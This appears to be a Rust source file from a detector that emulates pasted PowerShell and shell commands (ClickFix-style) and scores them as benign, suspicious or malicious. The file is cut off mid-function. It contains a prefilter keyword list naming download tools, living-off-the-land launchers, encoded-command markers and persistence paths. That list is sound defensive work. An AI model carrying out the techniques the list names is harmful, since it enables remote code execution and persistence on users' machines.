mod binary_classification;
mod calibration;
mod report_binary;
mod report_causal;
mod report_files;
mod report_network;
mod report_platform;
mod report_signature;
mod report_trace;
mod rules;

use aho_corasick::{AhoCorasick, AhoCorasickBuilder};
pub use binary_classification::BinaryCapability;
pub use calibration::{
    calibrate, CalibrationClass, CalibrationFeature, CalibrationFrequency, CalibrationInput,
    CalibrationReport, CalibrationSummary,
};
use emulator_core::{
    sha256_hex, AnalysisLimits, Engine, EventKind, HostSnapshot, InspectionStatus, NetworkActivity,
    NetworkPolicy, Observable, ObservableKind, ScriptSignatureStatus,
};
pub use report_binary::{
    BinaryInspection, BinaryInspectionRecord, ReportBinaryFormat, ReportBinaryHardening,
    ReportBinaryImport, ReportBinaryIndicator, ReportBinaryIndicatorKind,
    ReportBinaryInspectionSource, ReportBinaryKind, ReportBinarySection, ReportInspectionStatus,
    ReportSignatureValidation, ReportSignatureValidationStatus,
};
pub use report_causal::{ReportCausalEdge, ReportCausalEntity, ReportCausalRelation};
pub use report_files::{
    ReportArtifact, ReportArtifactKind, ReportExtendedAttribute, ReportVirtualDirectory,
    ReportVirtualFile,
};
pub use report_network::{ReportNetworkActivity, ReportNetworkOutcome};
pub use report_platform::ReportHostPlatform;
pub use report_signature::{
    ReportScriptEncoding, ReportScriptSignatureInspection, ReportScriptSignatureRecord,
    ReportScriptSignatureSource, ReportScriptSignatureStatus, ReportScriptSigner,
    ReportScriptTimestamp, ReportSignatureBlockStyle,
};
pub use report_trace::{ReportEngine, ReportEventKind, ReportTraceEvent};
#[cfg(test)]
use rules::add_script_signature_findings;
use rules::evaluate_rules;
use runbox_emulator::{Runbox, RunboxError, RunboxInput};
use serde::{Deserialize, Serialize};
use std::collections::BTreeSet;
use std::fmt::Write as _;
use std::sync::LazyLock;
use thiserror::Error;
use url::Url;

pub const REPORT_SCHEMA_VERSION: &str = "8";
pub const MAX_DETECTOR_INPUT_BYTES: usize = 1024 * 1024;
pub const DEFAULT_SAFE_SOURCE_URLS: &[&str] = &["https://gh.io/copilot-install"];

#[derive(Debug, Clone)]
struct SafeUrlPrefix {
    scheme: String,
    host: String,
    port: Option<u16>,
    path: String,
    display: String,
}

#[derive(Debug, Clone)]
pub struct SafeSourcePolicy {
    exact: BTreeSet<String>,
    prefixes: Vec<SafeUrlPrefix>,
}

impl Default for SafeSourcePolicy {
    fn default() -> Self {
        let mut policy = Self::empty();
        for url in DEFAULT_SAFE_SOURCE_URLS {
            policy
                .add_exact_url(url)
                .expect("default safe source URL is valid");
        }
        policy
    }
}

impl SafeSourcePolicy {
    #[must_use]
    pub const fn empty() -> Self {
        Self {
            exact: BTreeSet::new(),
            prefixes: Vec::new(),
        }
    }

    /// Add one exact trusted source URL.
    ///
    /// # Errors
    ///
    /// Returns an error when the value is not an HTTP(S) URL or contains credentials.
    pub fn add_exact_url(&mut self, value: &str) -> Result<(), String> {
        self.exact.insert(normalize_safe_url(value)?);
        Ok(())
    }

    /// Add a trusted URL prefix constrained to the same scheme, host, and port.
    ///
    /// # Errors
    ///
    /// Returns an error when the value is not an HTTP(S) URL, contains credentials,
    /// or includes a query string.
    pub fn add_url_prefix(&mut self, value: &str) -> Result<(), String> {
        let url = parse_safe_url(value)?;
        if url.query().is_some() {
            return Err("safe source prefixes must not contain a query".into());
        }
        let prefix = SafeUrlPrefix {
            scheme: url.scheme().into(),
            host: url.host_str().unwrap_or_default().to_ascii_lowercase(),
            port: url.port_or_known_default(),
            path: url.path().into(),
            display: url.to_string(),
        };
        if !self
            .prefixes
            .iter()
            .any(|existing| existing.display == prefix.display)
        {
            self.prefixes.push(prefix);
        }
        Ok(())
    }

    pub fn remove_exact_url(&mut self, value: &str) -> bool {
        normalize_safe_url(value).is_ok_and(|value| self.exact.remove(&value))
    }

    pub fn remove_url_prefix(&mut self, value: &str) -> bool {
        let Ok(url) = parse_safe_url(value) else {
            return false;
        };
        let display = url.to_string();
        let previous = self.prefixes.len();
        self.prefixes.retain(|prefix| prefix.display != display);
        self.prefixes.len() != previous
    }

    #[must_use]
    pub fn is_safe(&self, value: &str) -> bool {
        let Ok(url) = parse_safe_url(value) else {
            return false;
        };
        if self.exact.contains(&url.to_string()) {
            return true;
        }
        self.prefixes.iter().any(|prefix| {
            url.scheme() == prefix.scheme
                && url
                    .host_str()
                    .is_some_and(|host| host.eq_ignore_ascii_case(&prefix.host))
                && url.port_or_known_default() == prefix.port
                && url.path().starts_with(&prefix.path)
        })
    }

    #[must_use]
    pub fn exact_urls(&self) -> Vec<&str> {
        self.exact.iter().map(String::as_str).collect()
    }

    #[must_use]
    pub fn url_prefixes(&self) -> Vec<&str> {
        self.prefixes
            .iter()
            .map(|prefix| prefix.display.as_str())
            .collect()
    }
}

fn parse_safe_url(value: &str) -> Result<Url, String> {
    let mut url = Url::parse(value).map_err(|error| format!("invalid safe source URL: {error}"))?;
    if !matches!(url.scheme(), "http" | "https") {
        return Err("safe source URLs must use HTTP or HTTPS".into());
    }
    if !url.username().is_empty() || url.password().is_some() {
        return Err("safe source URLs must not contain credentials".into());
    }
    if url.host_str().is_none() {
        return Err("safe source URLs must contain a host".into());
    }
    url.set_fragment(None);
    Ok(url)
}

fn normalize_safe_url(value: &str) -> Result<String, String> {
    Ok(parse_safe_url(value)?.to_string())
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub rule_id: String,
    pub title: String,
    pub severity: Severity,
    pub score: u8,
    pub evidence: Vec<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Verdict {
    Benign,
    Suspicious,
    Malicious,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RiskLevel {
    None,
    Low,
    Medium,
    High,
    Critical,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RiskAssessment {
    pub score: u8,
    pub level: RiskLevel,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Confidence {
    pub score: u8,
    pub completeness: f32,
    pub unsupported_operations: usize,
    pub limits_reached: usize,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct InputSummary {
    pub kind: String,
    pub size: usize,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub sha256: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum IocKind {
    Url,
    Domain,
    IpAddress,
    FilePath,
    RegistryPath,
    Command,
    Sha256,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Ioc {
    pub kind: IocKind,
    pub value: String,
    pub source: String,
    pub depth: usize,
}

impl From<Observable> for Ioc {
    fn from(observable: Observable) -> Self {
        let kind = match observable.kind {
            ObservableKind::Url => IocKind::Url,
            ObservableKind::Domain => IocKind::Domain,
            ObservableKind::IpAddress => IocKind::IpAddress,
            ObservableKind::FilePath => IocKind::FilePath,
            ObservableKind::RegistryPath => IocKind::RegistryPath,
            ObservableKind::Command => IocKind::Command,
            ObservableKind::Sha256 => IocKind::Sha256,
        };
        Self {
            kind,
            value: observable.value,
            source: observable.source,
            depth: observable.depth,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AnalysisReport {
    pub schema_version: String,
    pub analysis_mode: AnalysisMode,
    pub analysis_status: AnalysisStatus,
    pub host_platform: ReportHostPlatform,
    pub input: InputSummary,
    pub verdict: Verdict,
    pub risk: RiskAssessment,
    pub confidence: Confidence,
    pub findings: Vec<Finding>,
    pub trace: Vec<ReportTraceEvent>,
    pub iocs: Vec<Ioc>,
    pub artifacts: Vec<ReportArtifact>,
    pub virtual_files: Vec<ReportVirtualFile>,
    pub virtual_directories: Vec<ReportVirtualDirectory>,
    #[serde(default)]
    pub binary_inspections: Vec<BinaryInspectionRecord>,
    #[serde(default)]
    pub script_signatures: Vec<ReportScriptSignatureRecord>,
    #[serde(default)]
    pub causal_edges: Vec<ReportCausalEdge>,
    pub network_urls: Vec<String>,
    pub network_activity: Vec<ReportNetworkActivity>,
    pub safe_network_urls: Vec<String>,
    pub warnings: Vec<String>,
    pub steps_used: usize,
    pub prefilter: PrefilterResult,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AnalysisMode {
    HotPath,
    Thorough,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AnalysisStatus {
    PrefilterOnly,
    Emulated,
    Partial,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum InputKind {
    RawCommand,
    PowerShellScript,
    BashScript,
    LinuxShellScript,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PrefilterSignal {
    CommandInterpreter,
    NativeLauncher,
    PowerShellSyntax,
    NetworkTool,
    NetworkLocator,
    ShellSyntax,
    ExecutableOrScript,
    EncodingOrObfuscation,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PrefilterDecision {
    DefinitelyBenign,
    Candidate,
    Oversized,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PrefilterResult {
    pub decision: PrefilterDecision,
    pub input_bytes: usize,
    pub signals: Vec<PrefilterSignal>,
}

const PREFILTER_PATTERNS: &[(&str, PrefilterSignal)] = &[
    ("powershell", PrefilterSignal::CommandInterpreter),
    ("pwsh", PrefilterSignal::CommandInterpreter),
    ("cmd.exe", PrefilterSignal::CommandInterpreter),
    ("cmd /c", PrefilterSignal::CommandInterpreter),
    ("cmd /k", PrefilterSignal::CommandInterpreter),
    ("%comspec%", PrefilterSignal::CommandInterpreter),
    ("bash", PrefilterSignal::CommandInterpreter),
    ("sh -c", PrefilterSignal::CommandInterpreter),
    ("python", PrefilterSignal::CommandInterpreter),
    ("osascript", PrefilterSignal::CommandInterpreter),
    ("systemctl", PrefilterSignal::CommandInterpreter),
    ("service ", PrefilterSignal::CommandInterpreter),
    ("sudo ", PrefilterSignal::CommandInterpreter),
    ("#!/bin/bash", PrefilterSignal::CommandInterpreter),
    ("#!/bin/sh", PrefilterSignal::CommandInterpreter),
    ("#!/bin/zsh", PrefilterSignal::CommandInterpreter),
    ("mshta", PrefilterSignal::NativeLauncher),
    ("rundll32", PrefilterSignal::NativeLauncher),
    ("regsvr32", PrefilterSignal::NativeLauncher),
    ("wscript", PrefilterSignal::NativeLauncher),
    ("cscript", PrefilterSignal::NativeLauncher),
    ("msiexec", PrefilterSignal::NativeLauncher),
    ("conhost", PrefilterSignal::NativeLauncher),
    ("pcalua", PrefilterSignal::NativeLauncher),
    ("schtasks", PrefilterSignal::NativeLauncher),
    ("cmdkey", PrefilterSignal::NativeLauncher),
    ("wmic", PrefilterSignal::NativeLauncher),
    ("for /f", PrefilterSignal::NativeLauncher),
    ("forfiles", PrefilterSignal::NativeLauncher),
    ("cmstp", PrefilterSignal::NativeLauncher),
    ("msbuild", PrefilterSignal::NativeLauncher),
    ("installutil", PrefilterSignal::NativeLauncher),
    ("reg add", PrefilterSignal::NativeLauncher),
    ("reg.exe", PrefilterSignal::NativeLauncher),
    ("sc create", PrefilterSignal::NativeLauncher),
    ("sc.exe", PrefilterSignal::NativeLauncher),
    ("makecab", PrefilterSignal::NativeLauncher),
    ("extrac32", PrefilterSignal::NativeLauncher),
    ("launchctl", PrefilterSignal::NativeLauncher),
    ("spctl", PrefilterSignal::NativeLauncher),
    ("xattr", PrefilterSignal::NativeLauncher),
    ("chmod +x", PrefilterSignal::NativeLauncher),
    ("crontab", PrefilterSignal::NativeLauncher),
    ("nohup", PrefilterSignal::NativeLauncher),
    ("setsid", PrefilterSignal::NativeLauncher),
    ("apt-get", PrefilterSignal::NativeLauncher),
    ("dpkg", PrefilterSignal::NativeLauncher),
    ("yum ", PrefilterSignal::NativeLauncher),
    ("dnf ", PrefilterSignal::NativeLauncher),
    ("rpm ", PrefilterSignal::NativeLauncher),
    ("ssh ", PrefilterSignal::NativeLauncher),
    ("nc ", PrefilterSignal::NativeLauncher),
    ("invoke-webrequest", PrefilterSignal::PowerShellSyntax),
    ("invoke-restmethod", PrefilterSignal::PowerShellSyntax),
    ("invoke-expression", PrefilterSignal::PowerShellSyntax),
    ("iex ", PrefilterSignal::PowerShellSyntax),
    ("iex(", PrefilterSignal::PowerShellSyntax),
    ("(irm ", PrefilterSignal::PowerShellSyntax),
    ("irm(", PrefilterSignal::PowerShellSyntax),
    (" irm ", PrefilterSignal::PowerShellSyntax),
    ("(iwr ", PrefilterSignal::PowerShellSyntax),
    (" iwr ", PrefilterSignal::PowerShellSyntax),
    ("new-object", PrefilterSignal::PowerShellSyntax),
    ("frombase64string", PrefilterSignal::PowerShellSyntax),
    ("encodedcommand", PrefilterSignal::PowerShellSyntax),
    ("$env:", PrefilterSignal::PowerShellSyntax),
    ("$(", PrefilterSignal::PowerShellSyntax),
    ("[system.", PrefilterSignal::PowerShellSyntax),
    ("[text.", PrefilterSignal::PowerShellSyntax),
    ("downloadfile", PrefilterSignal::PowerShellSyntax),
    ("downloadstring", PrefilterSignal::PowerShellSyntax),
    ("start-bitstransfer", PrefilterSignal::PowerShellSyntax),
    ("start-process", PrefilterSignal::PowerShellSyntax),
    ("set-itemproperty", PrefilterSignal::PowerShellSyntax),
    ("new-itemproperty", PrefilterSignal::PowerShellSyntax),
    ("set-mppreference", PrefilterSignal::PowerShellSyntax),
    ("add-mppreference", PrefilterSignal::PowerShellSyntax),
    ("register-scheduledtask", PrefilterSignal::PowerShellSyntax),
    ("new-scheduledtask", PrefilterSignal::PowerShellSyntax),
    ("set-netfirewall", PrefilterSignal::PowerShellSyntax),
    ("add-type", PrefilterSignal::PowerShellSyntax),
    ("reflection.assembly", PrefilterSignal::PowerShellSyntax),
    ("curl", PrefilterSignal::NetworkTool),
    ("wget", PrefilterSignal::NetworkTool),
    ("bitsadmin", PrefilterSignal::NetworkTool),
    ("certutil", PrefilterSignal::NetworkTool),
    ("finger ", PrefilterSignal::NetworkTool),
    ("http://", PrefilterSignal::NetworkLocator),
    ("https://", PrefilterSignal::NetworkLocator),
    ("hxxp", PrefilterSignal::NetworkLocator),
    ("ftp://", PrefilterSignal::NetworkLocator),
    ("javascript:", PrefilterSignal::NetworkLocator),
    ("vbscript:", PrefilterSignal::NetworkLocator),
    ("\\\\", PrefilterSignal::NetworkLocator),
    ("&&", PrefilterSignal::ShellSyntax),
    ("||", PrefilterSignal::ShellSyntax),
    ("|", PrefilterSignal::ShellSyntax),
    ("^", PrefilterSignal::ShellSyntax),
    (">", PrefilterSignal::ShellSyntax),
    (".exe", PrefilterSignal::ExecutableOrScript),
    (".dll", PrefilterSignal::ExecutableOrScript),
    (".msi", PrefilterSignal::ExecutableOrScript),
    (".ps1", PrefilterSignal::ExecutableOrScript),
    (".hta", PrefilterSignal::ExecutableOrScript),
    (".vbs", PrefilterSignal::ExecutableOrScript),
    (".js", PrefilterSignal::ExecutableOrScript),
    (".sct", PrefilterSignal::ExecutableOrScript),
    (".cpl", PrefilterSignal::ExecutableOrScript),
    (".wsf", PrefilterSignal::ExecutableOrScript),
    (".jse", PrefilterSignal::ExecutableOrScript),
    (".vbe", PrefilterSignal::ExecutableOrScript),
    (".sh", PrefilterSignal::ExecutableOrScript),
    (".command", PrefilterSignal::ExecutableOrScript),
    (".dmg", PrefilterSignal::ExecutableOrScript),
    (".pkg", PrefilterSignal::ExecutableOrScript),
    ("/tmp/", PrefilterSignal::ExecutableOrScript),
    ("/library/launchagents", PrefilterSignal::ExecutableOrScript),
    (
        "/library/launchdaemons",
        PrefilterSignal::ExecutableOrScript,
    ),
    ("/etc/systemd/system", PrefilterSignal::ExecutableOrScript),
    ("/.config/systemd/user", PrefilterSignal::ExecutableOrScript),
    ("/etc/cron.", PrefilterSignal::ExecutableOrScript),
    ("/var/spool/cron", PrefilterSignal::ExecutableOrScript),
    ("/etc/rc.local", PrefilterSignal::ExecutableOrScript),
    (".service", PrefilterSignal::ExecutableOrScript),
    (".desktop", PrefilterSignal::ExecutableOrScript),
    ("\\currentversion\\run", PrefilterSignal::ExecutableOrScript),
    ("shell:startup", PrefilterSignal::ExecutableOrScript),
    (
        "start menu\\programs\\startup",
        PrefilterSignal::ExecutableOrScript,
    ),
    ("base64", PrefilterSignal::EncodingOrObfuscation),
    ("-enc ", PrefilterSignal::EncodingOrObfuscation),
    ("charcode", PrefilterSignal::EncodingOrObfuscation),
    ("gzip", PrefilterSignal::EncodingOrObfuscation),
    ("deflatestream", PrefilterSignal::EncodingOrObfuscation),
];

static PREFILTER_MATCHER: LazyLock<AhoCorasick> = LazyLock::new(|| {
    AhoCorasickBuilder::new()
        .ascii_case_insensitive(true)
        .build(PREFILTER_PATTERNS.iter().map(|(pattern, _)| *pattern))
        .expect("prefilter patterns are valid")
});

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DetectorInput {
    pub kind: InputKind,
    /// Decoded text that is emulated and scored.
    pub content: String,
    /// Original bytes when the input came from a file or byte stream. Hashes,
    /// sizes and script-signature verification use these bytes when present.
    pub original_bytes: Option<Vec<u8>>,
}

impl DetectorInput {
    /// Build an input from original bytes, decoding UTF-8 (with or without a
    /// BOM) or BOM-marked UTF-16 while keeping the bytes for verification.
    ///
    /// # Errors
    ///
    /// Returns an error when the bytes exceed the input limit or are not valid
    /// text in a supported encoding.
    pub fn from_bytes(kind: InputKind, bytes: Vec<u8>) -> Result<Self, DetectorError> {
        Self::from_bytes_with_limit(kind, bytes, MAX_DETECTOR_INPUT_BYTES)
    }

    /// Builds a byte-oriented input using an explicit byte limit.
    ///
    /// # Errors
    ///
    /// Returns an error when the bytes exceed `limit` or have an invalid encoding.
    pub fn from_bytes_with_limit(
        kind: InputKind,
        bytes: Vec<u8>,
        limit: usize,
    ) -> Result<Self, DetectorError> {
        if bytes.len() > limit {
            return Err(DetectorError::InputTooLarge);
        }
        let content = decode_text_bytes(&bytes)?;
        Ok(Self {
            kind,
            content,
            original_bytes: Some(bytes),
        })
    }

    fn text(kind: InputKind, content: impl Into<String>) -> Self {
        Self {
            kind,
            content: content.into(),
            original_bytes: None,
        }
    }

    #[must_use]
    pub fn raw_command(content: impl Into<String>) -> Self {
        Self::text(InputKind::RawCommand, content)
    }

    #[must_use]
    pub fn powershell_script(content: impl Into<String>) -> Self {
        Self::text(InputKind::PowerShellScript, content)
    }

    #[must_use]
    pub fn bash_script(content: impl Into<String>) -> Self {
        Self::text(InputKind::BashScript, content)
    }

    #[must_use]
    pub fn linux_shell_script(content: impl Into<String>) -> Self {
        Self::text(InputKind::LinuxShellScript, content)
    }
}

/// Decode script bytes as UTF-8 (optionally BOM-prefixed) or BOM-marked UTF-16.
///
/// # Errors
///
/// Returns an error when the bytes are not valid text in a supported encoding.
pub fn decode_text_bytes(bytes: &[u8]) -> Result<String, DetectorError> {
    let invalid = |error: &dyn std::fmt::Display| DetectorError::InvalidEncoding(error.to_string());
    if let Some(bytes) = bytes.strip_prefix(&[0xef, 0xbb, 0xbf]) {
        return std::str::from_utf8(bytes)
            .map(str::to_owned)
            .map_err(|error| invalid(&error));
    }
    let utf16 = |bytes: &[u8], decode: fn([u8; 2]) -> u16| {
        if bytes.len() % 2 != 0 {
            return Err(DetectorError::InvalidEncoding(
                "UTF-16 input has an incomplete code unit".into(),
            ));
        }
        let units = bytes
            .chunks_exact(2)
            .map(|chunk| decode([chunk[0], chunk[1]]))
            .collect::<Vec<_>>();
        String::from_utf16(&units).map_err(|error| invalid(&error))
    };
    if let Some(bytes) = bytes.strip_prefix(&[0xff, 0xfe]) {
        return utf16(bytes, u16::from_le_bytes);
    }
    if let Some(bytes) = bytes.strip_prefix(&[0xfe, 0xff]) {
        return utf16(bytes, u16::from_be_bytes);
    }
    std::str::from_utf8(bytes)
        .map(str::to_owned)
        .map_err(|error| invalid(&error))
}

#[derive(Debug, Error)]
pub enum DetectorError {
    #[error(transparent)]
    Runbox(#[from] RunboxError),
    #[error("detector input exceeds the configured byte limit")]
    InputTooLarge,
    #[error("detector input is not valid text: {0}")]
    InvalidEncoding(String),
}

#[derive(Debug, Clone)]
pub struct Detector {
    limits: AnalysisLimits,
    network_policy: NetworkPolicy,
    safe_sources: SafeSourcePolicy,
}

impl Default for Detector {
    fn default() -> Self {
        Self::new(AnalysisLimits::default())
    }
}

impl Detector {
    #[must_use]
    pub fn new(limits: AnalysisLimits) -> Self {
        Self {
            limits,
            network_policy: NetworkPolicy::default(),
            safe_sources: SafeSourcePolicy::default(),
        }
    }

    #[must_use]
    pub fn with_network_policy(mut self, policy: NetworkPolicy) -> Self {
        self.network_policy = policy;
        self
    }

    #[must_use]
    pub fn with_safe_source_policy(mut self, policy: SafeSourcePolicy) -> Self {
        self.safe_sources = policy;
        self
    }

    /// Add an exact trusted source URL.
    ///
    /// # Errors
    ///
    /// Returns an error when the URL is invalid for a safe source.
    pub fn add_safe_source_url(&mut self, url: &str) -> Result<(), String> {
        self.safe_sources.add_exact_url(url)
    }

    /// Add a trusted source URL prefix.
    ///
    /// # Errors
    ///
    /// Returns an error when the URL prefix is invalid.
    pub fn add_safe_source_prefix(&mut self, url: &str) -> Result<(), String> {
        self.safe_sources.add_url_prefix(url)
    }

    #[must_use]
    pub const fn safe_sources(&self) -> &SafeSourcePolicy {
        &self.safe_sources
    }

    #[must_use]
    pub fn prefilter(content: &str) -> PrefilterResult {
        Self::prefilter_with_limit(content, MAX_DETECTOR_INPUT_BYTES)
    }

    #[must_use]
    pub fn prefilter_with_limit(content: &str, limit: usize) -> PrefilterResult {
        if content.len() > limit {
            return PrefilterResult {
                decision: PrefilterDecision::Oversized,
                input_bytes: content.len(),
                signals: Vec::new(),
            };
        }
        if content.trim().is_empty() {
            return PrefilterResult {
                decision: PrefilterDecision::DefinitelyBenign,
                input_bytes: content.len(),
                signals: Vec::new(),
            };
        }
        let mut matched_signals = [false; 8];
        for matched in PREFILTER_MATCHER.find_iter(content) {
            let signal = PREFILTER_PATTERNS[matched.pattern().as_usize()].1;
            matched_signals[signal as usize] = true;
        }
        if contains_long_base64_token(content.as_bytes()) {
            matched_signals[PrefilterSignal::EncodingOrObfuscation as usize] = true;
        }
        if contains_powershell_call_syntax(content.as_bytes()) {
            matched_signals[PrefilterSignal::PowerShellSyntax as usize] = true;
        }
        let signals = prefilter_signals(matched_signals);
        let only_contextual = signals.iter().all(|signal| {
            matches!(
                signal,
                PrefilterSignal::NetworkLocator | PrefilterSignal::ShellSyntax
            )
        });
        let has_network = signals.contains(&PrefilterSignal::NetworkLocator);
        let has_shell = signals.contains(&PrefilterSignal::ShellSyntax);
        let decision = if signals.is_empty() || (only_contextual && !(has_network && has_shell)) {
            PrefilterDecision::DefinitelyBenign
        } else {
            PrefilterDecision::Candidate
        };
        PrefilterResult {
            decision,
            input_bytes: content.len(),
            signals,
        }
    }

    #[must_use]
    pub fn infer_input_kind(content: &str) -> InputKind {
        // A trailing line ending is transport framing (stdin, interactive
        // submission), not multiline syntax. Hashes and spans keep the input.
        let content = content.trim_end_matches(['\r', '\n']);
        let lowercase = content.to_ascii_lowercase();
        if looks_like_powershell_script(content, &lowercase) {
            return InputKind::PowerShellScript;
        }
        if looks_like_macos_shell(&lowercase) {
            return InputKind::BashScript;
        }
        if looks_like_linux_shell(content, &lowercase) {
            return InputKind::LinuxShellScript;
        }
        if Self::prefilter(content).decision == PrefilterDecision::DefinitelyBenign {
            return InputKind::RawCommand;
        }
        if content.contains('\n') || content.trim_start().starts_with('$') {
            InputKind::PowerShellScript
        } else {
            InputKind::RawCommand
        }
    }

    /// Emulate an input and produce an explainable detection report.
    ///
    /// # Errors
    ///
    /// Returns an error when the detector input exceeds its configured limit.
    pub fn analyze(&self, input: DetectorInput) -> Result<AnalysisReport, DetectorError> {
        self.analyze_with_mode(input, AnalysisMode::HotPath)
    }

    /// Analyze an input without allowing the prefilter to skip emulation.
    ///
    /// # Errors
    ///
    /// Returns an error when the detector input exceeds its configured limit.
    pub fn analyze_full(&self, input: DetectorInput) -> Result<AnalysisReport, DetectorError> {
        self.analyze_with_mode(input, AnalysisMode::Thorough)
    }

    /// Analyze an input using the selected performance mode.
    ///
    /// # Errors
    ///
    /// Returns an error when the detector input exceeds its configured limit.
    pub fn analyze_with_mode(
        &self,
        input: DetectorInput,
        mode: AnalysisMode,
    ) -> Result<AnalysisReport, DetectorError> {
        self.analyze_with_mode_retaining_runbox(input, mode)
            .map(|(report, _)| report)
    }

    /// Analyze an input and retain its Runbox for querying complete evidence.
    ///
    /// A prefilter-only report has no Runbox. Partial analyses retain the
    /// Runbox and its evidence just like successfully emulated inputs.
    ///
    /// # Errors
    ///
    /// Returns an error when the detector input exceeds its configured limit.
    pub fn analyze_with_mode_retaining_runbox(
        &self,
        input: DetectorInput,
        mode: AnalysisMode,
    ) -> Result<(AnalysisReport, Option<Runbox>), DetectorError> {
        let DetectorInput {
            kind,
            content,
            original_bytes,
        } = input;
        let source_bytes = original_bytes.as_deref().unwrap_or(content.as_bytes());
        if content.len() > self.limits.max_input_bytes
            || source_bytes.len() > self.limits.max_input_bytes
        {
            return Err(DetectorError::InputTooLarge);
        }
        let prefilter = Self::prefilter_with_limit(&content, self.limits.max_input_bytes);
        let input_kind = input_kind_name(kind);
        let direct_signature_candidate = has_signature_block_markers(kind, &content);
        if mode == AnalysisMode::HotPath
            && prefilter.decision == PrefilterDecision::DefinitelyBenign
            && !direct_signature_candidate
        {
            return Ok((
                prefilter_benign_report(input_kind, source_bytes.len(), prefilter, mode),
                None,
            ));
        }
        let input_summary = summarize_candidate_input(input_kind, source_bytes);
        let mut runbox = match kind {
            InputKind::BashScript => Runbox::new_macos(self.limits.clone()),
            InputKind::LinuxShellScript => Runbox::new_linux(self.limits.clone()),
            InputKind::RawCommand | InputKind::PowerShellScript => Runbox::new(self.limits.clone()),
        };
        // Keep ClickFix's existing empty-response model for exploring
        // potential download chains without enabling network access.
        runbox.host_mut().set_default_network_response_text("");
        runbox
            .host_mut()
            .set_network_policy(self.network_policy.clone());
        if direct_signature_candidate {
            // Inspect through the host so the input shares the inspection
            // count/byte budget and cache with scripts seen during emulation.
            runbox.host_mut().inspect_script_signature_bytes(
                "input.ps1",
                source_bytes,
                Engine::Runbox,
                0,
            );
        }
        let result = runbox.emulate(match kind {
            InputKind::RawCommand => RunboxInput::RawCommand(content.clone()),
            InputKind::PowerShellScript => RunboxInput::PowerShellScript(content.clone()),
            InputKind::BashScript => RunboxInput::BashScript(content.clone()),
            InputKind::LinuxShellScript => RunboxInput::LinuxShellScript(content.clone()),
        });
        let (analysis_status, snapshot) = match result {
            Ok(result) => (AnalysisStatus::Emulated, result.snapshot),
            Err(error) => {
                let mut snapshot = runbox.host().snapshot();
                let warning = format!("analysis ended early: {error}");
                if snapshot.warnings.len() < self.limits.max_warnings
                    && !snapshot.warnings.contains(&warning)
                {
                    snapshot.warnings.push(warning);
                }
                (AnalysisStatus::Partial, snapshot)
            }
        };
        let findings = evaluate_rules(
            rule_input(kind, &content, &snapshot),
            &snapshot,
            &self.safe_sources,
        );
        let risk = assess_risk(&findings);
        let verdict = verdict_for_score(risk.score);
        let confidence = assess_confidence(&snapshot);
        let (network_urls, safe_network_urls) =
            collect_network_urls(&snapshot.network_activity, &self.safe_sources);

        let report = AnalysisReport {
            schema_version: REPORT_SCHEMA_VERSION.into(),
            analysis_mode: mode,
            analysis_status,
            host_platform: snapshot.platform.into(),
            input: input_summary,
            verdict,
            risk,
            confidence,
            findings,
            trace: report_trace::map_trace(snapshot.trace),
            iocs: snapshot.observables.into_iter().map(Ioc::from).collect(),
            artifacts: report_files::map_artifacts(snapshot.artifacts),
            virtual_files: report_files::map_files(snapshot.virtual_files),
            virtual_directories: report_files::map_directories(snapshot.virtual_directories),
            binary_inspections: binary_classification::classify_inspections(
                snapshot.binary_inspections,
            ),
            script_signatures: report_signature::map_signatures(snapshot.script_signatures),
            causal_edges: report_causal::map_edges(snapshot.causal_edges),
            network_urls,
            network_activity: report_network::map_network(snapshot.network_activity),
            safe_network_urls,
            warnings: snapshot.warnings,
            steps_used: snapshot.steps_used,
            prefilter,
        };
        Ok((report, Some(runbox)))
    }
}

fn collect_network_urls(
    activity: &[NetworkActivity],
    safe_sources: &SafeSourcePolicy,
) -> (Vec<String>, Vec<String>) {
    let urls = activity
        .iter()
        .flat_map(network_activity_urls)
        .collect::<BTreeSet<_>>();
    let safe = urls
        .iter()
        .filter(|url| safe_sources.is_safe(url))
        .map(|url| (*url).to_owned())
        .collect();
    (urls.into_iter().map(str::to_owned).collect(), safe)
}

fn network_activity_urls(activity: &NetworkActivity) -> impl Iterator<Item = &str> {
    std::iter::once(activity.url.as_str())
        .chain(activity.redirect_urls.iter().map(String::as_str))
        .chain(activity.final_url.iter().map(String::as_str))
}

fn prefilter_signals(matched: [bool; 8]) -> Vec<PrefilterSignal> {
    const SIGNALS: [PrefilterSignal; 8] = [
        PrefilterSignal::CommandInterpreter,
        PrefilterSignal::NativeLauncher,
        PrefilterSignal::PowerShellSyntax,
        PrefilterSignal::NetworkTool,
        PrefilterSignal::NetworkLocator,
        PrefilterSignal::ShellSyntax,
        PrefilterSignal::ExecutableOrScript,
        PrefilterSignal::EncodingOrObfuscation,
    ];
    SIGNALS
        .into_iter()
